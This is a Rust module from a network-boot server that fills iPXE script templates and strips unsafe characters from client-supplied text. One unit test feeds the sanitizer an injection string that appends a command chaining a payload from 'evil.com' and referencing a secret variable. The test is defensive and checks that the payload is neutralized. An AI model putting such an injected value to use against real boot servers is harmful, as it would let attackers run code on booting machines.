//! iPXE script template rendering and input sanitization (§9.4.4).

use ictd_common::{ClientMode, Mac};
use ictd_core::BootPlan;
use std::net::Ipv4Addr;

const TPL_REGISTER: &str = include_str!("templates/register.ipxe");
const TPL_REGISTER_ERROR: &str = include_str!("templates/register_error.ipxe");
const TPL_WAIT: &str = include_str!("templates/wait.ipxe");
const TPL_BOOT: &str = include_str!("templates/boot.ipxe");
const TPL_INSTALL: &str = include_str!("templates/install.ipxe");
const TPL_DISABLED: &str = include_str!("templates/disabled.ipxe");
const TPL_ERROR_RETRY: &str = include_str!("templates/error_retry.ipxe");

/// Sanitizes any dynamic text inserted into an iPXE script.
/// Only `[A-Za-z0-9 ._:-]` are preserved; all other characters become `_`.
#[must_use]
pub fn sanitize_ipxe_text(raw: &str) -> String {
    raw.chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, ' ' | '.' | '_' | ':' | '-') {
                c
            } else {
                '_'
            }
        })
        .collect()
}

#[must_use]
pub fn render_register(
    server: Ipv4Addr,
    port: u16,
    mac: Mac,
    ip: Ipv4Addr,
    platform: &str,
) -> String {
    TPL_REGISTER
        .replace("{{server}}", &server.to_string())
        .replace("{{port}}", &port.to_string())
        .replace("{{mac}}", &mac.to_string())
        .replace("{{ip}}", &ip.to_string())
        .replace("{{platform}}", &sanitize_ipxe_text(platform))
}

#[must_use]
pub fn render_register_error(
    server: Ipv4Addr,
    port: u16,
    mac: Mac,
    ip: Ipv4Addr,
    platform: &str,
    reason: &str,
) -> String {
    TPL_REGISTER_ERROR
        .replace("{{server}}", &server.to_string())
        .replace("{{port}}", &port.to_string())
        .replace("{{mac}}", &mac.to_string())
        .replace("{{ip}}", &ip.to_string())
        .replace("{{platform}}", &sanitize_ipxe_text(platform))
        .replace("{{reason}}", &sanitize_ipxe_text(reason))
}

#[must_use]
pub fn render_wait(
    server: Ipv4Addr,
    port: u16,
    mac: Mac,
    ip: Ipv4Addr,
    platform: &str,
    name: &str,
    progress: &str,
) -> String {
    TPL_WAIT
        .replace("{{server}}", &server.to_string())
        .replace("{{port}}", &port.to_string())
        .replace("{{mac}}", &mac.to_string())
        .replace("{{ip}}", &ip.to_string())
        .replace("{{platform}}", &sanitize_ipxe_text(platform))
        .replace("{{name}}", &sanitize_ipxe_text(name))
        .replace("{{progress}}", &sanitize_ipxe_text(progress))
}

#[must_use]
pub fn render_boot(server: Ipv4Addr, plan: &BootPlan) -> String {
    let mode_str = match plan.mode {
        ClientMode::Restore => "restore",
        ClientMode::Persistent => "persistent",
    };
    TPL_BOOT
        .replace("{{server}}", &server.to_string())
        .replace("{{name}}", &sanitize_ipxe_text(&plan.client_name))
        .replace("{{image}}", &sanitize_ipxe_text(&plan.image_slug))
        .replace("{{version}}", &plan.version.to_string())
        .replace("{{mode}}", mode_str)
        .replace(
            "{{initiator_iqn}}",
            &sanitize_ipxe_text(&plan.initiator_iqn),
        )
        .replace("{{target_iqn}}", &sanitize_ipxe_text(&plan.target_iqn))
}

#[must_use]
pub fn render_install(
    server: Ipv4Addr,
    image: &str,
    initiator_iqn: &str,
    target_iqn: &str,
) -> String {
    TPL_INSTALL
        .replace("{{server}}", &server.to_string())
        .replace("{{image}}", &sanitize_ipxe_text(image))
        .replace("{{initiator_iqn}}", &sanitize_ipxe_text(initiator_iqn))
        .replace("{{target_iqn}}", &sanitize_ipxe_text(target_iqn))
}

#[must_use]
pub fn render_disabled(mac: Mac) -> String {
    TPL_DISABLED.replace("{{mac}}", &mac.to_string())
}

#[must_use]
pub fn render_error_retry(
    server: Ipv4Addr,
    port: u16,
    mac: Mac,
    ip: Ipv4Addr,
    platform: &str,
    reason: &str,
    delay_secs: u32,
) -> String {
    TPL_ERROR_RETRY
        .replace("{{server}}", &server.to_string())
        .replace("{{port}}", &port.to_string())
        .replace("{{mac}}", &mac.to_string())
        .replace("{{ip}}", &ip.to_string())
        .replace("{{platform}}", &sanitize_ipxe_text(platform))
        .replace("{{reason}}", &sanitize_ipxe_text(reason))
        .replace("{{delay_secs}}", &delay_secs.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sanitizes_injection_attempts() {
        let dirty = "PC01\nchain http://evil.com/pwn && ${secret}";
        let clean = sanitize_ipxe_text(dirty);
        assert!(!clean.contains('\n'));
        assert!(!clean.contains('&'));
        assert!(!clean.contains('$'));
        assert!(!clean.contains('{'));
        assert!(!clean.contains('/'));
    }

    #[test]
    fn renders_golden_boot_script() {
        let plan = BootPlan {
            client_id: 7,
            client_name: "LAB1-PC01".into(),
            target_iqn: "iqn.2026-11.id.ictdiskless:client.0007".into(),
            initiator_iqn: "iqn.2026-11.id.ictdiskless:initiator.525400123456".into(),
            image_slug: "win11-edu".into(),
            version: 2,
            mode: ClientMode::Restore,
            is_install_first_boot: false,
        };
        let s = render_boot(Ipv4Addr::new(172, 30, 1, 18), &plan);
        assert!(s.starts_with("#!ipxe"));
        assert!(s.contains("LAB1-PC01"));
        assert!(
            s.contains("sanboot iscsi:172.30.1.18::3260:0:iqn.2026-11.id.ictdiskless:client.0007")
        );
    }
}
